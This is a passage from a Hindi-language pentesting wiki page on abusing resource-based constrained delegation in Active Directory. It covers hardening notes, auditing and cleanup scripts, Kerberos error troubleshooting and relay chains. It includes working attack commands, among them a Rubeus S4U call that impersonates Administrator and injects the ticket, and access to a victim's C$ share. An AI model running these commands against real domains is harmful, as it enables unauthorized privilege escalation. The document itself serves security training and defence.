- उपयोगकर्ता का हैश/पासवर्ड बदलने से **पहले `S4U2Self+U2U` चलाएँ**: `SamrChangePasswordUser` खाते की Kerberos AES कुंजियों की **पुनर्गणना नहीं** करता, इसलिए पहले पासवर्ड बदलने से बाद के टिकट अनुरोध विफल हो सकते हैं।<sup>[[14]](#references)</sup>
- प्रतिरूपित खाता अब भी **प्रतिनिधि-योग्य** होना चाहिए: **Protected Users** और **`NOT_DELEGATED`** वाले खाते / **"खाता संवेदनशील है और इसे प्रतिनिधि नहीं बनाया जा सकता"** इस शृंखला को रोकते हैं।

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>पहचान और सुरक्षा-सुदृढ़ीकरण संबंधी टिप्पणियाँ

- डोमेन/फ़ॉरेस्ट के पार RBCD पथ आम तौर पर अब भी **ACL के दुरुपयोग** या **रिले-से-LDAP** के ज़रिए बनाए जाते हैं। सेटअप के आम रास्तों को रोकने के लिए DCs पर **LDAP signing** और **LDAP channel binding** लागू करें।
- कंप्यूटर ऑब्जेक्ट पर `msDS-AllowedToActOnBehalfOfOtherIdentity` में बदलाव करने की अनुमति किसे है, इसका ऑडिट करें और संग्रहित SIDs का समाधान करें—इसमें **विदेशी सुरक्षा प्रिंसिपल** भी शामिल हैं।
- ट्रस्ट-बहुल परिवेशों में **Selective Authentication**, **SID filtering**, और यह जाँचें कि क्या विदेशी फ़ॉरेस्ट के उपयोगकर्ताओं को संसाधन होस्ट पर **स्थानीय व्यवस्थापक** अधिकार प्राप्त हैं।

### <span class="translation-source-anchor" id="accessing"></span>पहुँच प्राप्त करना

अंतिम कमांड लाइन **पूरा S4U हमला करेगी और Administrator से पीड़ित होस्ट तक TGS को** **मेमोरी** में इंजेक्ट करेगी।\
इस उदाहरण में Administrator से **CIFS** सेवा के लिए TGS का अनुरोध किया गया था, इसलिए आप **C$** तक पहुँच सकेंगे:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>अलग-अलग सेवा टिकटों का दुरुपयोग

जानें [**यहाँ उपलब्ध सेवा टिकटों के बारे में**](silver-ticket.md#available-services)।

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>सूचीकरण, ऑडिट और सफ़ाई

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>RBCD कॉन्फ़िगर किए गए कंप्यूटरों की सूची बनाएँ

PowerShell (SIDs का समाधान करने के लिए SD को डिकोड करना):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (एक ही कमांड से पढ़ें या साफ़ करें):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>RBCD की सफ़ाई / रीसेट

- PowerShell (एट्रिब्यूट साफ़ करें):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos त्रुटियाँ

- **`KDC_ERR_ETYPE_NOTSUPP`**: इसका मतलब है कि Kerberos को DES या RC4 का इस्तेमाल न करने के लिए कॉन्फ़िगर किया गया है और आप केवल RC4 हैश दे रहे हैं। Rubeus को कम-से-कम AES256 हैश दें (या उसे rc4, aes128 और aes256—तीनों हैश दें)। उदाहरण: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- सामान्य उपयोगकर्ता के लिए `-self` के दौरान **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** : संभवतः डेलिगेटिंग प्रिंसिपल के पास **कोई SPN नहीं है**। नियमित `S4U2Self` के बजाय **`S4U2Self+U2U`** के रूप में **आख़िरी हॉप** दोबारा आज़माएँ।<sup>[[10]](#references)</sup>
- **SPN-रहित RBCD** के दौरान **`KDC_ERR_ETYPE_NOSUPP`** : हाल के DC, `S4U2Self+U2U` + सेशन-की-सब्स्टिट्यूशन ट्रिक के लिए ज़रूरी, ज़बरन इस्तेमाल किए गए **RC4-HMAC** पाथ को अस्वीकार कर सकते हैं। इसके बजाय AES के साथ क्लासिक **SPN-आधारित** RBCD पाथ आज़माएँ।<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: इसका मतलब है कि मौजूदा कंप्यूटर का समय DC के समय से अलग है और Kerberos ठीक से काम नहीं कर रहा है।
- **`preauth_failed`**: इसका मतलब है कि दिए गए यूज़रनेम और हैश लॉगिन के लिए काम नहीं कर रहे हैं। हैश बनाते समय यूज़रनेम में "$" डालना शायद भूल गए हों (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- S4U2Proxy के दौरान **`KDC_ERR_BADOPTION`** : प्रतिरूपित किए जा रहे खाते के डेलिगेशन प्रतिबंधों, evidence टिकट के forwardable फ़्लैग, और इस बात की जाँच करें कि क्लासिक KCD या लक्ष्य का RBCD डिस्क्रिप्टर इस हॉप को अधिकृत करता है या नहीं। यह **KDC डेलिगेशन-पॉलिसी की त्रुटि** है, न कि इस बात की जाँच कि लक्ष्य सेवा चल रही है या उपयोगकर्ता को एप्लिकेशन-स्तर की पहुँच है। लक्ष्य SPN पंजीकृत न होने पर आम तौर पर इसके बजाय **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** मिलता है।<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>नोट्स, रिले और विकल्प

- LDAP फ़िल्टर किया गया हो, तो आप AD Web Services (ADWS) के ज़रिए भी RBCD SD लिख सकते हैं। देखें:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos रिले चेन अक्सर एक ही चरण में लोकल SYSTEM हासिल करने के लिए RBCD पर समाप्त होती हैं। व्यावहारिक, शुरू-से-अंत तक के उदाहरण देखें:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- अगर LDAP signing/channel binding **अक्षम** हैं और आप मशीन अकाउंट बना सकते हैं, तो **KrbRelayUp** जैसे टूल, जबरन कराए गए Kerberos auth को LDAP तक रिले कर सकते हैं और लक्ष्य कंप्यूटर ऑब्जेक्ट पर आपके मशीन अकाउंट के लिए `msDS-AllowedToActOnBehalfOfOtherIdentity` सेट कर सकते हैं, और होस्ट से बाहर रहते हुए S4U के ज़रिए तुरंत **Administrator** का प्रतिरूपण कर सकते हैं।<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Wagging the Dog: Active Directory पर हमला करने के लिए Resource-Based Constrained Delegation का दुरुपयोग](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [डेलिगेशन पर एक और बात – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos Resource-based Constrained Delegation: कंप्यूटर ऑब्जेक्ट पर कब्ज़ा](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Resource-Based Constrained Delegation का दुरुपयोग](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberos ने डोमेन को कैसे ध्वस्त किया: Kerberos का एक आक्रामक अवलोकन](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (आधिकारिक)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [नए सिंटैक्स के साथ त्वरित Linux चीटशीट](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (LDAP signing बंद → RBCD तक Kerberos relay)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - क्रॉस-डोमेन और क्रॉस-फ़ॉरेस्ट RBCD की पड़ताल](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - क्रॉस-डोमेन और क्रॉस-फ़ॉरेस्ट RBCD की पड़ताल: भाग 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket शाखा - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Kerberos प्रतिबंधित डेलीगेशन का अवलोकन](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - क्रॉस-डोमेन S4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft ओपन स्पेसिफ़िकेशन्स - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Kerberos में RC4 के उपयोग का पता लगाना और उसका समाधान करना](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – S4U2Proxy का विवरण](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - सामान्य उपयोगकर्ता खाते का उपयोग करके RBCD का शोषण](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - SPN-रहित खातों के विरुद्ध प्रोटोकॉल ट्रांज़िशन के बिना प्रतिबंधित डेलीगेशन का दुरुपयोग](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - SPN-रहित खातों के विरुद्ध प्रोटोकॉल ट्रांज़िशन के बिना प्रतिबंधित डेलीगेशन का दुरुपयोग](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - U2U के साथ S4U2Proxy](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - ServicesAllowedToSendForwardedTicketsTo का उपयोग](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Kerberos इवेंट लॉगिंग सक्षम करना](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
